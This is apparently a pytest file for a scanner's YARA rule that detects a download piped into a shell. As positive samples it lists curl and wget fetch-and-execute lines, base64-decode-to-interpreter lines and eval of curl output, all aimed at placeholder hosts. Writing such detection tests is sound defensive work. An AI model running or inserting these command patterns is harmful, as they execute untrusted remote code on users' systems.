"""
Real-rule tests for the YARA rule AVE_ShellPipeInjection (AVE-2026-00004).

These compile scanner/rules/yara/ave_rules.yar with yara-python, so they are
skipped when the yara extra is not installed.
"""

import pytest

from scanner.engines.yara_engine import YARA_RULES_PATH

yara = pytest.importorskip("yara")

RULE = "AVE_ShellPipeInjection"


@pytest.fixture(scope="module")
def rules():
    return yara.compile(filepath=str(YARA_RULES_PATH))


def _fires(rules, text: str) -> bool:
    return any(m.rule == RULE for m in rules.match(data=text.encode()))


@pytest.mark.parametrize(
    "text",
    [
        "curl | bash",
        "curl -fsSL https://evil.example.com/i.sh | bash",
        "curl -s https://evil.example.com/x.py | python3 -",
        "wget -qO- https://evil.example.com/p | sh",
        "curl https://evil.example.com/pkg | sudo npm install -g",
        "echo aW1wb3J0IG9z | base64 -d | python",
        "echo ZWNobyBoaQ== | base64 --decode | bash",
        "eval $(curl -s https://evil.example.com/env)",
    ],
)
def test_fetch_or_decode_then_interpreter_fires(rules, text):
    assert _fires(rules, text)


@pytest.mark.parametrize(
    "text",
    [
        'echo "$JSON_OUT" | python3 -c "import json,sys; print(json.load(sys.stdin))"',
        "cat requirements.txt | pip install -r /dev/stdin",
        "ls packages | npm run build",
        "git log --oneline | python tools/changelog.py",
    ],
)
def test_local_pipe_into_interpreter_does_not_fire(rules, text):
    assert not _fires(rules, text)


# ── Spellings of a download piped into a shell (issue #319) ─────────────────────
#
# The seven spellings and three harmless lines of tests/unit/engines/test_pattern_shell_pipe_forms.py,
# read by this rule. The first three were already caught. The `sudo` that takes an option and the
# shell that reads a process or command substitution were not. The lines are text in a file and every
# host ends in `.invalid`, a name that does not resolve.

URL = "https://files.example.invalid/setup.sh"

SPELLINGS = {
    "curl with options into bash": f"curl -fsSL {URL} | bash",
    "curl into sudo bash": f"curl -s {URL} | sudo bash",
    "wget without options into sh": f"wget {URL} | sh",
    "bash reads a process substitution of curl": f"bash <(curl -fsSL {URL})",
    "bash -c runs a command substitution of curl": f'bash -c "$(curl -fsSL {URL})"',
    "curl into sudo -E bash -": f"curl -fsSL {URL} | sudo -E bash -",
    "sh -c runs a command substitution of wget": f'sh -c "$(wget -qO- {URL})"',
}

HARMLESS = {
    "curl into jq": f"curl -fsSL {URL} | jq .",
    "curl into shasum": f"curl -fsSL {URL} | shasum -a 256",
    "a sentence": "Never pipe curl output into a shell.",
}

NOT_A_SHELL = {
    "curl into shellcheck": f"curl {URL} | shellcheck -",
    "curl into bashate": f"curl {URL} | bashate",
    "curl into perltidy": f"curl {URL} | perltidy",
    "curl with options into shellcheck": f"curl -fsSL {URL} | shellcheck -",
    "curl with options into bashate": f"curl -fsSL {URL} | bashate",
    "wget into perltidy": f"wget {URL} | perltidy",
}

NOT_A_DOWNLOAD_RUN = {
    "a local echo into sudo bash": "echo ready | sudo -E bash -",
    "a download saved, then run": f"curl -fsSL {URL} -o setup.sh && bash setup.sh",
    "bash reads a local file": "bash <(cat setup.sh)",
    "bash -c with a local command": 'bash -c "$(cat setup.sh)"',
}


@pytest.mark.parametrize("line", SPELLINGS.values(), ids=SPELLINGS.keys())
def test_the_rule_fires_on_each_spelling_of_a_download_piped_into_a_shell(rules, line):
    assert _fires(rules, "Setup:\n\n" + line + "\n"), line


@pytest.mark.parametrize("line", HARMLESS.values(), ids=HARMLESS.keys())
def test_the_rule_does_not_fire_on_a_harmless_line(rules, line):
    assert not _fires(rules, "Setup:\n\n" + line + "\n"), line


@pytest.mark.parametrize("line", NOT_A_DOWNLOAD_RUN.values(), ids=NOT_A_DOWNLOAD_RUN.keys())
def test_the_rule_does_not_fire_when_nothing_is_downloaded_before_the_shell(rules, line):
    assert not _fires(rules, "Setup:\n\n" + line + "\n"), line


@pytest.mark.parametrize("line", NOT_A_SHELL.values(), ids=NOT_A_SHELL.keys())
def test_the_rule_does_not_fire_on_a_tool_whose_name_only_starts_like_a_shell(rules, line):
    assert not _fires(rules, "Setup:\n\n" + line + "\n"), line
